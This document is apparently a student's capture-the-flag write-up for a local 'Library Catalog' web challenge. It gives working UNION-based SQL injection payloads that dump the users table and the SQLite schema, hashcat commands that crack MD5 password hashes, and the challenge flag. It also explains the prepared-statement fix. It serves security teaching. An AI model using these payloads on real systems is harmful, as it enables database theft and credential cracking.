Write-up Library Catalog
=============================


**Your Name**: `Luca Artinian`  
**Student ID**: `2052772`  
**Challenge Name**: `Library Catalog (Web 1b)`    
**Today's secret**: -/-  


Write-up
--------

### 1. Flag

**Flag**: `spritz{b00k5_4r3_k3y5_t0_kn0wl3dg3}`


### 2. Vulnerability

**Primary Vulnerability**: `SQL Injection`

**Secondary Vulnerabilities (if any)**: `Information Exposure: Exposed Developer Notes`

**Description**: The application contains a SQL Injection vulnerability in its library search functionality, allowing user-controlled input to alter the intended behavior of database queries and disclose information beyond the intended search results.

The developer also left a hint pointing to a text file containing a *TODO* list exposing more sensitive information. 

**How did you identify it?**: Navigating to the address `http://localhost:8091/` shows a **University Library Catalog**, which allows users to input text into a search box to find books by title, author, or category. Searching the library catalog seemed to produce a *pattern-matching* search, as inputs such as `a` returned as results all books containing the letter `a` in any one of the columns of the table `'books`, as mentioned in the description. 

Knowing the `books` table contained columns `title`, `author`, `isbn`, `year`, and `category`, I assumed the underlying SQL query in the backend to be something like the query below, where I purposely don't make any assumptions about the type for each column:

```sql
SELECT * FROM books
WHERE title LIKE '%input%' 
    OR author LIKE '%input%' 
    OR category LIKE '%input%';
```   

I then purposely tried to cause errors by providing input containing SQL characters:

1. Using `'` gave the error: *Error: unrecognized token: "'"*
2. Using `' select` gave the error: *Error: near "select": syntax error*
3. Using `' '` gave the error: *Error: near "'%'": syntax error*
4. Using `%` produced the full list of 8 books found in the catalog.

Using the **Inspector**, I found a comment `<!-- There is still a lot to do. /TODO.txt -->`.  
Navigating to the endpoint `http://localhost:8091/TODO.txt` showed a *TODO* list seemingly left by accident by the developer:

```text
TODO Items __before__ final release October 31st

* [x] change background color
* [x] disable login mechaism (as per librarians' request)
* [x] public demonstration on October 1st
* [ ] remove secret `flag` user from demonstration from the users table
* [ ] check the issue with quotationmarks in search... weird
* [ ] maybe learn about SQL injection via `UNION`. (https://www.w3schools.com/sql/sql_union.asp)
* [x] get paid!
```

After seeing this, I learned that the `users` table contained an entry with username `flag` and that **SQL Injection** was very likely the underlying vulnerability (which I then confirmed in the exploit section)


### 3. Weakness

**Description**: The application searches the catalog by taking the user-controlled input and using it directly in the apparent string concatenation for constructing the SQL query used on the backend. This allows attackers to use specially crafted input that modifies the underlying SQL query's intended behavior. The weakness exists due to the application not safely separating the user-controlled input from the actual SQL query construction.


### 4. Exploit

**Name**: UNION-based SQL Injection

**Description**: Since the SQL query seems to be using some sort of *unsafe* string concatenation when constructing the SQL query, I can use special SQL characters to extend the behaviour of the actual SQL query being used in the backend. 

**How does it work? (Cause/Effect)**: After finding the `/TODO.txt` endpoint and knowing that the `users` table contained the columns `username` and `password`, I used a `UNION` attack to gather more information from the `users` table. I first closed the original SQL query being performed on the `books` table by using the single quotation mark, `'`, which then allowed me to introduce a `UNION SELECT` operation using the values `username`, `password`, `null`, `null`, `null`, where I needed the extra three `null` values in order to have the same number of operands for the `UNION` operation to work successfully. I then forced the SQL interpreter to ignore anything after this by ending with the `--` comment introducer.

Using the input `' UNION SELECT username, password, null, null, null FROM users --` now showed 11 books, where the 3 extra entries found in the result were shown as:

```text
admin
by c4ca4238a0b923820dcc509a6f75849b
ISBN: None | Year: None | Category: None
flag
by spritz{b00k5_4r3_k3y5_t0_kn0wl3dg3}
ISBN: None | Year: None | Category: None
librarian
by c81e728d9d4c2f636f067f89cc14862c
ISBN: None | Year: None | Category: None
```

**Counter measures/Difficulties**: If no Internet access was allowed, or the URL given by the `TODO.txt` file was not available, not remembering the `UNION` attack syntax might have taken me longer, or at the very least made me look at one of my uploaded notes.


### 5. Countermeasures

**Name and briefly describe one Countermeasure**: A potential countermeasure could be having the application separate the user-supplied input from the actual SQL structure. As seen in the lecture slides, for example, by using prepared statements with bound parameters. For example, having the SQL query defined separately by using `?` for placeholder values and surrounding the user-controlled input (now treated as a value) with `%` characters to preserve the original partial matching logic of the query.

**How would it affect your exploit?**: The user-controlled input would be treated entirely as a literal search term, even if it contained special SQL characters such as `'` or `--`. This would prevent my injection from altering the SQL query, since the additional SQL instructions would no longer be interpreted as actual SQL characters.


### 6. Comments

(**Note1:**) Remembering the exercise we had seen where I also used *UNION-based SQL Injection*, I tested to see if the database was using *SQLite* in the backend by checking the reference table `sqlite_schema`. I was able to successfully find the **CREATE definitions** for all three tables using the input `' UNION SELECT sql,type,null,null,null FROM sqlite_schema --`, which showed the 8 books as well as the following three entries:

```text
CREATE TABLE books ( id integer primary key autoincrement, title text not null, author text not null, isbn text not null, year integer not null, category text not null )
by table
ISBN: None | Year: None | Category: None
CREATE TABLE sqlite_sequence(name,seq)
by table
ISBN: None | Year: None | Category: None
CREATE TABLE users ( id integer primary key autoincrement, username text not null, password text not null )
by table
ISBN: None | Year: None | Category: None
```

(**Note2:**) Interestingly, the `admin` and `librarian` both had a hash-looking value:  
`c4ca4238a0b923820dcc509a6f75849b` and `c81e728d9d4c2f636f067f89cc14862c`. 

Analyzing both using `hashid <hash>` showed **MD5 hash** as being likely and using `hashcat` in *brute-force* mode with `hashcat -a 3 -m 0 c4ca4238a0b923820dcc509a6f75849b` and `hashcat -a 3 -m 0 c81e728d9d4c2f636f067f89cc14862c` cracked them and yielded the values `1` and `2`, respectively.

This aligned with the **CREATE definitions** found in the `users` table in which it states `id integer primary key autoincrement`. This made me wonder whether the developer chose password values corresponding to the automatically generated user identifiers, although I did not verify this relationship.

